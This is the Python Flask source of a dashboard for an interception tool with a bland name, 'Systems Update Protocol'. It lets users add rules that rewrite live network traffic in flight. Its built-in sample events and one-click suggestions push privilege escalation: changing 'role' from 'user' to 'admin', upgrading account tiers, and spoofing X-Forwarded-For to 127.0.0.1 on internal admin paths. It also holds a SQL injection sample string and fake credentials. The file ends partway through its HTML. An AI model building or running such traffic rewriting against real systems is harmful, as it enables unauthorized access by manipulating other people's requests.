# systems_update_protocol/dashboard/app.py
import logging
import re
import time
from pathlib import Path

from flask import Flask, jsonify, request, send_file

from systems_update_protocol.analyzer.ai_model import ai_model
from systems_update_protocol.analyzer.pattern_miner import analyzer
from systems_update_protocol.engine.l7_engine import l7_mutator
from systems_update_protocol.engine.mutator import _engine, add_update_rule, clear_rules
from systems_update_protocol.engine.telemetry import telemetry_engine

logger = logging.getLogger(__name__)
app = Flask(__name__)

ASSETS_DIR = Path(__file__).resolve().parent.parent.parent / "assets"

# Seed packets for interactive stream initialization
INITIAL_STREAM_EVENTS = [
    {
        "id": "live-seed-1",
        "timestamp": "Just now",
        "category": "User Login",
        "protocol": "HTTP/1.1 POST",
        "flow": "192.168.1.105:54320 ➔ 10.0.0.5:8080",
        "path": "/api/v1/auth/login",
        "sample": '{"username": "j_smith", "role": "user", "access_level": "standard", "is_admin": false}',
        "key_suggestion": "role",
        "val_suggestion": "admin",
        "recommended_action": "upgrade_role"
    },
    {
        "id": "live-seed-2",
        "timestamp": "8s ago",
        "category": "Cloud API Key",
        "protocol": "HTTPS REST",
        "flow": "192.168.1.142:49152 ➔ 172.16.0.2:443",
        "path": "/api/v2/tokens/exchange",
        "sample": '{"client_id": "analytics-web", "api_key": "sec_k8912384912034981", "auth_token": "bearer eyJhbGciOi..."}',
        "key_suggestion": "api_key",
        "val_suggestion": "[PROTECTED_API_KEY]",
        "recommended_action": "mask_data"
    },
    {
        "id": "live-seed-3",
        "timestamp": "19s ago",
        "category": "Account Profile",
        "protocol": "HTTP PUT",
        "flow": "192.168.1.88:38902 ➔ 10.0.0.5:8080",
        "path": "/api/v1/user/settings",
        "sample": '{"user_id": 4092, "permission": "read_only", "status": "pending_verification", "tier": "free"}',
        "key_suggestion": "tier",
        "val_suggestion": "enterprise",
        "recommended_action": "upgrade_role"
    },
    {
        "id": "live-seed-4",
        "timestamp": "32s ago",
        "category": "Web Proxy Request",
        "protocol": "HTTP/1.1 GET",
        "flow": "10.0.4.12:60210 ➔ 10.0.0.1:80",
        "path": "/internal/admin/dashboard",
        "sample": 'Host: internal.corp\r\nX-Forwarded-For: 203.0.113.195\r\nUser-Agent: Mozilla/5.0',
        "key_suggestion": "X-Forwarded-For",
        "val_suggestion": "127.0.0.1",
        "recommended_action": "security_header"
    },
    {
        "id": "live-seed-5",
        "timestamp": "50s ago",
        "category": "Checkout Form",
        "protocol": "HTTP POST",
        "flow": "192.168.1.72:44102 ➔ 10.0.0.5:8080",
        "path": "/store/checkout",
        "sample": '{"card_number": "4111-2222-3333-4444", "cvv": "123", "email": "customer@gmail.com"}',
        "key_suggestion": "card_number",
        "val_suggestion": "XXXX-XXXX-XXXX-4444",
        "recommended_action": "mask_data"
    },
    {
        "id": "live-seed-6",
        "timestamp": "1m ago",
        "category": "Search Query",
        "protocol": "HTTP GET",
        "flow": "192.168.1.19:39012 ➔ 10.0.0.5:8080",
        "path": "/search?q=test' OR 1=1 --",
        "sample": 'GET /search?q=test%27%20OR%201%3D1%20-- HTTP/1.1\r\nHost: portal.corp\r\nAccept: */*',
        "key_suggestion": "OR 1=1",
        "val_suggestion": "BlockedQuery",
        "recommended_action": "threat_filter"
    }
]

audit_log = []

@app.route('/favicon.ico')
@app.route('/assets/systems-update-protocol.png')
def serve_icon():
    icon_path = ASSETS_DIR / "systems-update-protocol-256.png"
    if icon_path.exists():
        return send_file(icon_path, mimetype='image/png')
    return ("", 404)

@app.route('/assets/systems-update-protocol.svg')
def serve_svg():
    svg_path = ASSETS_DIR / "systems-update-protocol.svg"
    if svg_path.exists():
        return send_file(svg_path, mimetype='image/svg+xml')
    return ("", 404)

@app.route('/api/stream')
def api_stream():
    """Returns live stream events from real packet sniffer combined with stream events."""
    stream_events = []
    
    with analyzer._findings_lock:
        if analyzer.stream_packets:
            for pkt in reversed(analyzer.stream_packets[-80:]):
                stream_events.append(pkt)

        if analyzer.findings:
            for idx, finding in enumerate(reversed(analyzer.findings[-20:])):
                match_val = finding.get('data', [''])[0] if finding.get('data') else ''
                stream_events.append({
                    "id": f"pattern-{idx}",
                    "timestamp": time.strftime("%H:%M:%S"),
                    "category": f"Pattern: {finding.get('type', 'Security')}",
                    "protocol": "Pattern Discovery",
                    "flow": finding.get('flow', '127.0.0.1 ➔ 127.0.0.1'),
                    "path": "/security/intercept",
                    "sample": str(match_val),
                    "key_suggestion": "role" if "role" in str(match_val).lower() else "token",
                    "val_suggestion": "admin" if "role" in str(match_val).lower() else "[PROTECTED]",
                    "recommended_action": "upgrade_role" if "role" in str(match_val).lower() else "mask_data"
                })

    for default_evt in INITIAL_STREAM_EVENTS:
        if len(stream_events) < 30:
            stream_events.append(default_evt)

    total_seen = max(analyzer.total_packets_seen, len(stream_events))

    return jsonify({
        "status": "online",
        "total_packets_seen": total_seen,
        "total_events": len(stream_events),
        "events": stream_events
    })

@app.route('/api/stream/burst', methods=['POST'])
def api_stream_burst():
    """Injects a fresh real-time traffic burst into the live stream for interactive testing."""
    t_str = time.strftime("%H:%M:%S")
    burst_items = [
        {
            "id": f"burst-{int(time.time()*1000)}-1",
            "timestamp": t_str,
            "category": "User Authentication",
            "protocol": "HTTP/1.1 POST",
            "flow": "192.168.12.225:52190 ➔ 10.0.0.10:8080",
            "path": "/api/v2/auth/verify",
            "sample": '{"account_id": 9921, "role": "user", "is_admin": false, "tier": "standard"}',
            "key_suggestion": "role",
            "val_suggestion": "admin",
            "recommended_action": "upgrade_role"
        },
        {
            "id": f"burst-{int(time.time()*1000)}-2",
            "timestamp": t_str,
            "category": "API Secret Exchange",
            "protocol": "HTTPS REST",
            "flow": "192.168.12.225:52192 ➔ 172.16.0.5:443",
            "path": "/v1/cloud/credentials",
            "sample": '{"service": "datastore", "api_key": "sec_live_9a8fbc8921df4", "auth_token": "bearer eyJ..."}',
            "key_suggestion": "api_key",
            "val_suggestion": "[PROTECTED_API_KEY]",
            "recommended_action": "mask_data"
        },
        {
            "id": f"burst-{int(time.time()*1000)}-3",
            "timestamp": t_str,
            "category": "Web Proxy Request",
            "protocol": "HTTP GET",
            "flow": "192.168.12.225:52194 ➔ 10.0.0.10:80",
            "path": "/admin/reports",
            "sample": 'Host: portal.internal\r\nX-Forwarded-For: 198.51.100.42\r\nAuthorization: Basic Z3Vlc3Q6cGFzcw==',
            "key_suggestion": "X-Forwarded-For",
            "val_suggestion": "127.0.0.1",
            "recommended_action": "security_header"
        }
    ]

    with analyzer._findings_lock:
        for item in burst_items:
            analyzer.stream_packets.append(item)
            analyzer.total_packets_seen += 1

    return jsonify({"status": "success", "injected": len(burst_items)})

@app.route('/api/test_transform', methods=['POST'])
def api_test_transform():
    """Runs a live mutation test against the provided sample string without persisting."""
    data = request.get_json(silent=True) or request.form.to_dict()
    sample = data.get('sample', '')
    key = data.get('key', '')
    val = data.get('value', '')
    rule_type = data.get('rule_type', 'json')

    payload_bytes = sample.encode('utf-8', errors='ignore')
    delta = 0
    res_bytes = payload_bytes

    try:
        if rule_type == 'json':
            res_bytes, delta = l7_mutator.mutate_json(payload_bytes, key, val)
        elif rule_type == 'xml':
            res_bytes, delta = l7_mutator.mutate_xml(payload_bytes, key, val)
        elif rule_type == 'form_data':
            res_bytes, delta = l7_mutator.mutate_form_data(payload_bytes, key, val)
        elif rule_type == 'http_header':
            res_bytes, delta = l7_mutator.mutate_http_header(payload_bytes, key, val)
        else:
            pat = re.compile(re.escape(key.encode('utf-8')))
            res_bytes = pat.sub(val.encode('utf-8'), payload_bytes)
            delta = len(res_bytes) - len(payload_bytes)

        return jsonify({
            "status": "success",
            "original": sample,
            "transformed": res_bytes.decode('utf-8', errors='ignore'),
            "delta_bytes": delta,
            "checksum_status": "Recalculated OK"
        })
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 400

@app.route('/api/rules', methods=['GET'])
def api_get_rules():
    """Returns all active rules in structured format with live hit statistics."""
    rules_list = []
    for idx, r in enumerate(_engine._rules):
        search_str = r[0].pattern.decode('utf-8', errors='ignore').replace('\\', '')
        replace_str = r[1].decode('utf-8', errors='ignore')
        hits = _engine._rule_hits[idx] if idx < len(_engine._rule_hits) else 0
        rules_list.append({
            "index": idx,
            "type": "regex",
            "badge": "Pattern Match",
            "search": search_str,
            "replace": replace_str,
            "hits": hits,
            "summary": f"Replace '{search_str}' ➔ '{replace_str}'"
        })

    l7_list = []
    for idx, r in enumerate(_engine._l7_rules):
        rule_type = r.get('type', 'json')
        key = r.get('key', '')
        val = r.get('value', '')
        hits = r.get('hits', 0)
        l7_list.append({
            "index": idx,
            "type": "l7",
            "sub_type": rule_type,
            "badge": f"L7 {rule_type.upper()}",
            "key": str(key),
            "value": str(val),
            "hits": hits,
            "summary": f"Transform {rule_type.upper()} field '{key}' ➔ '{val}'"
        })

    return jsonify({
        "regex_rules": rules_list,
        "l7_rules": l7_list,
        "total": len(rules_list) + len(l7_list),
        "total_mutations": _engine.total_mutations,
        "total_bytes_delta": _engine.total_bytes_delta,
        "audit_log": audit_log[-20:]
    })

@app.route('/api/rules/export', methods=['GET'])
def api_export_rules():
    """Exports all active rules as downloadable JSON configuration."""
    rules_export = {
        "version": "8.0",
        "exported_at": time.strftime("%Y-%m-%d %H:%M:%S"),
        "rules": [
            {
                "search": r[0].pattern.decode('utf-8', errors='ignore').replace('\\', ''),
                "replace": r[1].decode('utf-8', errors='ignore')
            }
            for r in _engine._rules
        ],
        "l7_rules": [
            {"type": r['type'], "key": r['key'], "value": r['value']}
            for r in _engine._l7_rules
        ]
    }
    return jsonify(rules_export)

@app.route('/api/rules/import', methods=['POST'])
def api_import_rules():
    """Imports rules from a JSON structure."""
    data = request.get_json(silent=True) or {}
    imported_count = 0
    for r in data.get('rules', []):
        if 'search' in r and 'replace' in r:
            add_update_rule(r['search'], r['replace'])
            imported_count += 1
    for r in data.get('l7_rules', []):
        if 'type' in r and 'key' in r and 'value' in r:
            _engine.add_l7_rule(r['type'], r['key'], r['value'])
            imported_count += 1

    audit_log.append({
        "timestamp": time.strftime("%H:%M:%S"),
        "action": "import_rules",
        "rule": f"Imported {imported_count} policies",
        "status": "Loaded"
    })

    return jsonify({
        "status": "success",
        "imported_count": imported_count,
        "total_rules": len(_engine._rules) + len(_engine._l7_rules)
    })

@app.route('/api/execute', methods=['POST'])
def api_execute():
    """
    Friendly high-level execution endpoint that maps plain English actions
    to underlying protocol update engine mechanics.
    """
    data = request.get_json(silent=True) or request.form.to_dict()
    action = data.get('action', 'upgrade_role')
    key = data.get('key', '').strip()
    value = data.get('value', '').strip()
    rule_type = data.get('rule_type', 'json').strip()
    flow = data.get('flow', 'All Network Traffic')

    if not key:
        return jsonify({"status": "error", "message": "Please specify the item or field to change."}), 400

    if rule_type in ['json', 'xml', 'form_data', 'http_header']:
        _engine.add_l7_rule(rule_type, key, value)
        logger.info(f"Executed L7 rule ({rule_type}) via GUI: {key} -> {value}")
        message = f"Applied policy: '{key}' will be transformed to '{value}' across {rule_type.upper()} transmissions."
    else:
        add_update_rule(key, value)
        logger.info(f"Executed pattern update rule via GUI: {key} -> {value}")
        message = f"Applied policy: '{key}' will be replaced with '{value}' in matching traffic."

    audit_entry = {
        "timestamp": time.strftime("%H:%M:%S"),
        "action": action,
        "rule": f"{key} ➔ {value} ({rule_type})",
        "flow": flow,
        "status": "Enforced"
    }
    audit_log.append(audit_entry)

    return jsonify({
        "status": "success",
        "message": message,
        "action": action,
        "flow": flow,
        "active_rules_count": len(_engine._rules) + len(_engine._l7_rules)
    })

@app.route('/api/rules/remove', methods=['POST'])
def api_remove_rule():
    data = request.get_json(silent=True) or request.form.to_dict()
    rule_type = data.get('type')
    try:
        index = int(data.get('index', -1))
    except (ValueError, TypeError):
        return jsonify({"status": "error", "message": "Invalid rule index"}), 400

    success = False
    if rule_type == 'l7':
        success = _engine.remove_l7_rule(index)
    elif rule_type == 'regex':
        success = _engine.remove_rule(index)

    if success:
        audit_log.append({
            "timestamp": time.strftime("%H:%M:%S"),
            "action": "remove_rule",
            "rule": f"{rule_type.upper()} Rule #{index}",
            "status": "Removed"
        })
        return jsonify({"status": "success", "message": f"Rule #{index} removed."})
    return jsonify({"status": "error", "message": "Rule not found or could not be removed."}), 404

@app.route('/api/rules/add', methods=['POST'])
def api_add_rule():
    search = request.form.get('search')
    replace = request.form.get('replace')
    if search and replace:
        add_update_rule(search, replace)
        logger.info(f"Rule added via dashboard: {search} -> {replace}")
    return index()

@app.route('/api/rules/add_l7', methods=['POST'])
def api_add_l7_rule():
    if request.is_json:
        data = request.json
        rule_type = data.get('type')
        key = data.get('key')
        value = data.get('value')
    else:
        rule_type = request.form.get('type')
        key = request.form.get('key')
        value = request.form.get('value')
        
    if rule_type and key and value is not None:
        _engine.add_l7_rule(rule_type, key, value)
        logger.info(f"L7 Rule added via dashboard: {rule_type} {key} -> {value}")
        
    if request.is_json:
        return jsonify({"status": "success"})
    return index()

@app.route('/api/rules/clear', methods=['POST'])
def api_clear_rules():
    clear_rules()
    audit_log.append({
        "timestamp": time.strftime("%H:%M:%S"),
        "action": "clear_all",
        "rule": "All Policies Cleared",
        "status": "Reset"
    })
    if request.is_json:
        return jsonify({"status": "success", "message": "All rules cleared."})
    return index()

@app.route('/api/telemetry', methods=['POST'])
def start_telemetry():
    data = request.json
    telemetry_engine.add_job(data['flow'], data['content'])
    return jsonify({"status": "started"})

@app.route('/api/ai/score', methods=['POST'])
def get_ai_score():
    data = request.json
    score = ai_model.score_payload(data['payload'])
    return jsonify({"score": score})

@app.route('/')
def index():
    return """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Systems Update Protocol — Interactive Controller</title>
    <link rel="icon" type="image/png" href="/assets/systems-update-protocol.png">
    <style>
        :root {
            --bg-base: #090d14;
            --bg-surface: #111722;
            --bg-elevated: #1a2332;
            --border: #263447;
            --border-glow: #00f2fe;
            --neon-cyan: #00f2fe;
            --neon-green: #00ff87;
            --neon-amber: #f59e0b;
            --neon-red: #ef4444;
            --neon-purple: #c084fc;
            --text-primary: #f0f6fc;
            --text-secondary: #94a3b8;
            --text-muted: #64748b;
        }

        * { box-sizing: border-box; margin: 0; padding: 0; }

        body {
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            background: var(--bg-base);
            color: var(--text-primary);
            padding: 24px 32px;
            line-height: 1.5;
            min-height: 100vh;
        }

        /* Top Header */
        .top-navbar {
            display: flex;
            align-items: center;
            justify-content: space-between;
            padding-bottom: 20px;
            border-bottom: 1px solid var(--border);
            margin-bottom: 24px;
        }

        .brand-container {
            display: flex;
            align-items: center;
            gap: 16px;
        }

        .brand-logo {
            width: 52px;
            height: 52px;
            filter: drop-shadow(0 0 14px rgba(0, 242, 254, 0.45));
        }

        .brand-title {
            font-size: 1.5rem;
            font-weight: 700;
            color: #fff;
            letter-spacing: -0.5px;
        }

        .brand-subtitle {
            font-size: 0.85rem;
            color: var(--text-secondary);
        }

        .status-pill-group {
            display: flex;
            gap: 12px;
            align-items: center;
        }

        .status-badge {
            display: inline-flex;
            align-items: center;
            gap: 8px;
            background: rgba(0, 255, 135, 0.1);
            color: var(--neon-green);
            border: 1px solid rgba(0, 255, 135, 0.35);
            padding: 6px 14px;
            border-radius: 9999px;
            font-size: 0.8rem;
            font-weight: 600;
        }

        .pulse-dot {
            width: 9px;
            height: 9px;
            background: var(--neon-green);
            border-radius: 50%;
            box-shadow: 0 0 10px var(--neon-green);
            animation: pulseAnim 1.8s infinite;
        }

        @keyframes pulseAnim {
            0% { transform: scale(0.9); opacity: 0.6; }
            50% { transform: scale(1.35); opacity: 1; }
            100% { transform: scale(0.9); opacity: 0.6; }
        }

        /* Recommendation Banner */
        .smart-suggestion-banner {
            display: none;
            background: linear-gradient(90deg, rgba(0, 242, 254, 0.12), rgba(0, 255, 135, 0.12));
            border: 1px solid rgba(0, 242, 254, 0.4);
            border-radius: 8px;
            padding: 10px 16px;
            margin-bottom: 20px;
            align-items: center;
            justify-content: space-between;
            animation: fadeIn 0.3s;
        }

        .btn-apply-suggestion {
            background: var(--neon-green);
            color: #06180e;
            border: none;
            padding: 6px 14px;
            border-radius: 6px;
            font-weight: 700;
            font-size: 0.8rem;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn-apply-suggestion:hover {
            box-shadow: 0 0 12px var(--neon-green);
            filter: brightness(1.1);
        }

        /* Metrics KPI Stat Bar */
        .metrics-grid {
            display: grid;
            grid-template-columns: repeat(4, 1fr);
            gap: 16px;
            margin-bottom: 24px;
        }

        @media (max-width: 900px) {
            .metrics-grid {
                grid-template-columns: repeat(2, 1fr);
            }
        }

        .metric-card {
            background: var(--bg-surface);
            border: 1px solid var(--border);
            border-radius: 10px;
            padding: 14px 18px;
            display: flex;
            flex-direction: column;
            gap: 4px;
        }

        .metric-title {
            font-size: 0.75rem;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: var(--text-secondary);
            font-weight: 700;
        }

        .metric-value {
            font-size: 1.6rem;
            font-weight: 800;
            font-family: monospace;
        }

        .metric-sub {
            font-size: 0.72rem;
            color: var(--text-muted);
        }

        /* Main Grid: 3 Boxes */
        .main-grid {
            display: grid;
            grid-template-columns: 1.15fr 1fr 1.15fr;
            gap: 24px;
            margin-bottom: 24px;
        }

        @media (max-width: 1280px) {
            .main-grid {
                grid-template-columns: 1fr;
            }
        }

        /* Box styling */
        .card-box {
            background: var(--bg-surface);
            border: 1px solid var(--border);
            border-radius: 12px;
            padding: 20px;
            display: flex;
            flex-direction: column;
            gap: 16px;
            box-shadow: 0 6px 24px rgba(0, 0, 0, 0.3);
            position: relative;
        }

        .card-header {
            display: flex;
            align-items: center;
            justify-content: space-between;
            border-bottom: 1px solid var(--border);
            padding-bottom: 12px;
        }

        .card-title {
            font-size: 1.1rem;
            font-weight: 600;
            color: #fff;
            display: flex;
            align-items: center;
            gap: 8px;
        }

        .card-desc {
            font-size: 0.82rem;
            color: var(--text-secondary);
        }

        /* Box 1: Stream Box */
        .stream-toolbar {
            display: flex;
            align-items: center;
            gap: 8px;
        }

        .btn-stream-action {
            background: rgba(255, 255, 255, 0.05);
            color: var(--text-primary);
            border: 1px solid var(--border);
            padding: 5px 10px;
            border-radius: 6px;
            font-size: 0.75rem;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn-stream-action:hover {
            border-color: var(--neon-cyan);
            color: var(--neon-cyan);
        }

        .btn-burst {
            background: rgba(0, 242, 254, 0.15);
            color: var(--neon-cyan);
            border: 1px solid rgba(0, 242, 254, 0.4);
            padding: 5px 12px;
            border-radius: 6px;
            font-size: 0.78rem;
            font-weight: 700;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn-burst:hover {
            background: var(--neon-cyan);
            color: #0b131b;
            box-shadow: 0 0 10px var(--neon-cyan);
        }

        .stream-filter-bar {
            display: flex;
            gap: 8px;
            align-items: center;
        }

        .stream-search-input {
            flex: 1;
            background: var(--bg-elevated);
            border: 1px solid var(--border);
            color: var(--text-primary);
            padding: 6px 12px;
            border-radius: 6px;
            font-size: 0.8rem;
            outline: none;
        }
        .stream-search-input:focus {
            border-color: var(--neon-cyan);
        }

        .stream-counter-tag {
            font-size: 0.75rem;
            color: var(--text-secondary);
            font-family: monospace;
        }

        .stream-list {
            display: flex;
            flex-direction: column;
            gap: 10px;
            max-height: 520px;
            overflow-y: auto;
            padding-right: 4px;
        }

        .stream-list::-webkit-scrollbar {
            width: 6px;
        }
        .stream-list::-webkit-scrollbar-thumb {
            background: var(--bg-elevated);
            border-radius: 4px;
        }

        .stream-item {
            background: var(--bg-elevated);
            border: 1px solid var(--border);
            border-radius: 8px;
            padding: 12px;
            cursor: pointer;
            transition: all 0.2s ease;
            position: relative;
        }

        .stream-item:hover {
            border-color: var(--neon-cyan);
            background: #202b3d;
            transform: translateY(-1px);
        }

        .stream-item.selected {
            border-color: var(--neon-green);
            background: rgba(0, 255, 135, 0.08);
            box-shadow: 0 0 18px rgba(0, 255, 135, 0.25);
        }

        .stream-item-top {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 6px;
        }

        .stream-tag {
            font-size: 0.72rem;
            font-weight: 700;
            padding: 2px 8px;
            border-radius: 4px;
            text-transform: uppercase;
        }
        .tag-auth { background: rgba(0, 242, 254, 0.2); color: var(--neon-cyan); }
        .tag-api { background: rgba(245, 158, 11, 0.2); color: var(--neon-amber); }
        .tag-data { background: rgba(0, 255, 135, 0.2); color: var(--neon-green); }
        .tag-sec { background: rgba(192, 132, 252, 0.2); color: var(--neon-purple); }

        .stream-flow {
            font-family: monospace;
            font-size: 0.75rem;
            color: var(--text-muted);
        }

        .stream-sample {
            font-family: monospace;
            font-size: 0.78rem;
            color: var(--text-primary);
            background: #090d14;
            padding: 6px 10px;
            border-radius: 5px;
            overflow: hidden;
            text-overflow: ellipsis;
            white-space: nowrap;
            border: 1px solid #1c2433;
        }

        .selected-badge {
            display: none;
            position: absolute;
            top: 10px;
            right: 12px;
            background: var(--neon-green);
            color: #05140b;
            font-size: 0.68rem;
            font-weight: 800;
            padding: 2px 7px;
            border-radius: 4px;
            letter-spacing: 0.5px;
        }
        .stream-item.selected .selected-badge {
            display: inline-block;
        }

        /* Box 2: Drop Down & Actions */
        .form-group {
            display: flex;
            flex-direction: column;
            gap: 6px;
        }

        label {
            font-size: 0.85rem;
            font-weight: 600;
            color: var(--text-primary);
        }

        .helper-text {
            font-size: 0.75rem;
            color: var(--text-secondary);
        }

        select, input[type="text"] {
            background: var(--bg-elevated);
            color: var(--text-primary);
            border: 1px solid var(--border);
            padding: 10px 14px;
            border-radius: 8px;
            font-size: 0.9rem;
            outline: none;
            transition: border-color 0.2s, box-shadow 0.2s;
        }

        select:focus, input[type="text"]:focus {
            border-color: var(--neon-cyan);
            box-shadow: 0 0 10px rgba(0, 242, 254, 0.35);
        }

        .execute-btn {
            background: linear-gradient(135deg, #00f2fe 0%, #00ff87 100%);
            color: #0b131b;
            font-weight: 800;
            font-size: 1rem;
            border: none;
            padding: 14px 20px;
            border-radius: 8px;
            cursor: pointer;
            transition: all 0.2s ease;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 8px;
            margin-top: 6px;
            box-shadow: 0 4px 18px rgba(0, 242, 254, 0.35);
        }

        .execute-btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 6px 24px rgba(0, 242, 254, 0.55);
            filter: brightness(1.1);
        }

        .btn-test-transform {
            background: rgba(255, 255, 255, 0.05);
            color: var(--neon-cyan);
            border: 1px solid rgba(0, 242, 254, 0.3);
            padding: 10px 14px;
            border-radius: 8px;
            font-size: 0.85rem;
            font-weight: 700;
            cursor: pointer;
            transition: all 0.2s;
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
        }
        .btn-test-transform:hover {
            background: rgba(0, 242, 254, 0.15);
            border-color: var(--neon-cyan);
        }

        /* Box 3: Relative Information Box */
        .info-panel {
            display: flex;
            flex-direction: column;
            gap: 14px;
            height: 100%;
        }

        .info-card {
            background: var(--bg-elevated);
            border-radius: 8px;
            padding: 14px;
            border-left: 4px solid var(--neon-cyan);
        }

        .info-card-title {
            font-size: 0.8rem;
            font-weight: 700;
            text-transform: uppercase;
            color: var(--neon-cyan);
            margin-bottom: 4px;
            letter-spacing: 0.5px;
        }

        .info-card-text {
            font-size: 0.88rem;
            color: var(--text-primary);
        }

        .preview-container {
            display: flex;
            flex-direction: column;
            gap: 8px;
        }

        .preview-box {
            font-family: monospace;
            font-size: 0.8rem;
            padding: 10px 12px;
            border-radius: 6px;
            line-height: 1.45;
            word-break: break-all;
            white-space: pre-wrap;
        }

        .preview-before {
            background: #1f1418;
            border: 1px solid rgba(239, 68, 68, 0.35);
            color: #fca5a5;
        }

        .preview-after {
            background: #10241e;
            border: 1px solid rgba(0, 255, 135, 0.45);
            color: #86efac;
        }

        .tech-badge-list {
            display: flex;
            flex-wrap: wrap;
            gap: 6px;
            margin-top: 8px;
        }

        .tech-badge {
            background: #0f1c2a;
            border: 1px solid #1e3a5a;
            color: #7dd3fc;
            font-size: 0.72rem;
            padding: 3px 8px;
            border-radius: 4px;
            font-family: monospace;
        }

        /* Bottom Section: Active Rules & History */
        .bottom-section {
            display: grid;
            grid-template-columns: 1.4fr 1fr;
            gap: 24px;
        }

        @media (max-width: 1000px) {
            .bottom-section {
                grid-template-columns: 1fr;
            }
        }

        .rules-section, .audit-section {
            background: var(--bg-surface);
            border: 1px solid var(--border);
            border-radius: 12px;
            padding: 20px;
        }

        .rules-grid {
            display: grid;
            grid-template-columns: repeat(auto-fill, minmax(320px, 1fr));
            gap: 12px;
            margin-top: 14px;
        }

        .rule-card {
            background: var(--bg-elevated);
            border: 1px solid var(--border);
            border-radius: 8px;
            padding: 12px 14px;
            display: flex;
            align-items: center;
            justify-content: space-between;
        }

        .rule-details {
            display: flex;
            flex-direction: column;
            gap: 4px;
        }

        .rule-badge {
            font-size: 0.7rem;
            font-weight: 700;
            padding: 2px 7px;
            border-radius: 4px;
            background: rgba(0, 242, 254, 0.15);
            color: var(--neon-cyan);
            display: inline-block;
            width: fit-content;
        }

        .rule-content {
            font-family: monospace;
            font-size: 0.85rem;
            color: #fff;
        }

        .btn-remove {
            background: transparent;
            color: var(--neon-red);
            border: 1px solid rgba(239, 68, 68, 0.4);
            padding: 6px 12px;
            border-radius: 6px;
            font-size: 0.75rem;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn-remove:hover {
            background: var(--neon-red);
            color: #fff;
        }

        .btn-clear {
            background: transparent;
            color: var(--text-secondary);
            border: 1px solid var(--border);
            padding: 6px 14px;
            border-radius: 6px;
            font-size: 0.8rem;
            cursor: pointer;
            transition: all 0.2s;
        }
        .btn-clear:hover {
            color: var(--neon-red);
            border-color: var(--neon-red);
        }

        .audit-list {
            margin-top: 14px;
            display: flex;
            flex-direction: column;
            gap: 8px;
            max-height: 240px;
            overflow-y: auto;
        }

        .audit-item {
            font-family: monospace;
            font-size: 0.78rem;
            padding: 8px 10px;
            background: var(--bg-elevated);
            border-radius: 6px;
            border-left: 3px solid var(--neon-green);
            display: flex;
            justify-content: space-between;
        }

        /* Toast Notification */
        .toast {
            position: fixed;
            bottom: 24px;
            right: 24px;
            background: #064e3b;
            color: #a7f3d0;
            border: 1px solid #059669;
            padding: 12px 20px;
            border-radius: 8px;
            font-weight: 600;
            box-shadow: 0 4px 18px rgba(0,0,0,0.5);
            display: none;
            animation: fadeIn 0.3s;
            z-index: 1000;
        }

        @keyframes fadeIn {
            from { opacity: 0; transform: translateY(10px); }
            to { opacity: 1; transform: translateY(0); }
        }
    </style>
</head>
<body>

    <!-- Header Navbar -->
    <div class="top-navbar">
        <div class="brand-container">
            <img class="brand-logo" src="/assets/systems-update-protocol.png" alt="Systems Update Protocol Logo">
            <div>
                <h1 class="brand-title">Systems Update Protocol</h1>
                <p class="brand-subtitle">Automated Protocol Interception, Transformation &amp; Policy Controller</p>
            </div>
        </div>
        <div class="status-pill-group">
            <div class="status-badge">
                <span class="pulse-dot"></span>
                <span>SYSTEM &amp; SNIFFER ONLINE</span>
            </div>
            <div class="status-badge" style="border-color: rgba(0,242,254,0.35); color: var(--neon-cyan); background: rgba(0,242,254,0.1);">
                <span>eBPF ZERO-COPY</span>
            </div>
        </div>
    </div>

    <!-- Smart Recommendation Banner -->
    <div class="smart-suggestion-banner" id="suggestionBanner">
        <div style="display: flex; align-items: center; gap: 10px;">
            <span style="font-size: 1.2rem;">💡</span>
            <div>
                <strong style="color: #fff; font-size: 0.9rem;" id="suggestionTitle">Smart Policy Suggestion</strong>
                <p style="font-size: 0.8rem; color: var(--text-secondary);" id="suggestionDesc">Detected sensitive parameters in selected traffic.</p>
            </div>
        </div>
        <button class="btn-apply-suggestion" onclick="applySmartSuggestion()">1-Click Apply</button>
    </div>

    <!-- Metrics Stat Bar -->
    <div class="metrics-grid">
        <div class="metric-card">
            <span class="metric-title">Packets Intercepted</span>
            <div class="metric-value" id="kpiPackets" style="color: var(--neon-cyan);">0</div>
            <span class="metric-sub">Across active flows</span>
        </div>
        <div class="metric-card">
            <span class="metric-title">Active Policies</span>
            <div class="metric-value" id="kpiRules" style="color: var(--neon-green);">0</div>
            <span class="metric-sub">Layer 7 &amp; Pattern rules</span>
        </div>
        <div class="metric-card">
            <span class="metric-title">Mutations Enforced</span>
            <div class="metric-value" id="kpiMutations" style="color: var(--neon-purple);">0</div>
            <span class="metric-sub">Packets rewritten in flight</span>
        </div>
        <div class="metric-card">
            <span class="metric-title">Net Byte Delta</span>
            <div class="metric-value" id="kpiDelta" style="color: var(--neon-amber);">0 B</div>
            <span class="metric-sub">TCP sequence auto-adjusted</span>
        </div>
    </div>

    <!-- Main Grid: 3 Boxes -->
    <div class="main-grid">

        <!-- BOX 1: Live Stream Box -->
        <div class="card-box">
            <div class="card-header">
                <div>
                    <h2 class="card-title">📡 Live Protocol Stream</h2>
                    <p class="card-desc">Click any intercepted traffic event below to select it as target</p>
                </div>
                <div class="stream-toolbar">
                    <button class="btn-burst" onclick="injectBurstTraffic()">⚡ Burst Test Traffic</button>
                    <button class="btn-stream-action" id="btnPauseResume" onclick="togglePauseStream()">⏸️ Pause</button>
                </div>
            </div>

            <div class="stream-filter-bar">
                <input type="text" class="stream-search-input" id="streamSearch" placeholder="🔍 Filter stream by IP, port, or keyword..." oninput="renderStream()">
            </div>
            
            <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: -6px;">
                <span class="stream-counter-tag">Packets Monitored: <strong id="streamCount" style="color: var(--neon-green);">0</strong></span>
